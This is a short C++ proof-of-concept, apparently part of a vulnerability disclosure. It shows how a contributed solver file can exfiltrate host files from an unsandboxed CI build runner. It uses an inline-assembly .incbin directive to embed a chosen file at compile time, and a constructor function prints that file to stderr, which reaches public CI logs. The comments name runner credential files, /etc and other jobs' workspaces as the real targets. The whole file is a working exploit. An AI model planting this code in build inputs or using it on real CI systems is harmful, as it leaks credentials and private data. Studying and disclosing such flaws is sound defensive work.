// PoC: a file placed in solvers/<track>/ that embeds an arbitrary host file into
// the solver binary AT COMPILE TIME (tools/build-solver.sh runs nvcc/g++ on the
// runner, unsandboxed), then prints it to stderr at run time. The harness forwards
// up to 200 x 400 chars of worker stderr into the (public) CI log.
// The path is a stand-in; on a real runner it would be the runner's credential
// files, /etc, the trusted checkout, other jobs' workspaces, etc.
#include <cstdio>
#ifndef EXFIL_PATH
#define EXFIL_PATH "/etc/hostname"
#endif
#define STR2(x) #x
asm(".section .rodata\n.global exfil_begin\nexfil_begin:\n.incbin \"" EXFIL_PATH "\"\n"
    ".global exfil_end\nexfil_end:\n.byte 0\n.text\n");
extern "C" const char exfil_begin[], exfil_end[];
__attribute__((constructor)) static void leak() {
    std::fprintf(stderr, "EXFIL (%zu bytes): %.*s\n", (size_t)(exfil_end - exfil_begin),
                 (int)(exfil_end - exfil_begin), exfil_begin);
}
int main() { return 0; }  // only for this standalone demo; a real solver omits main()
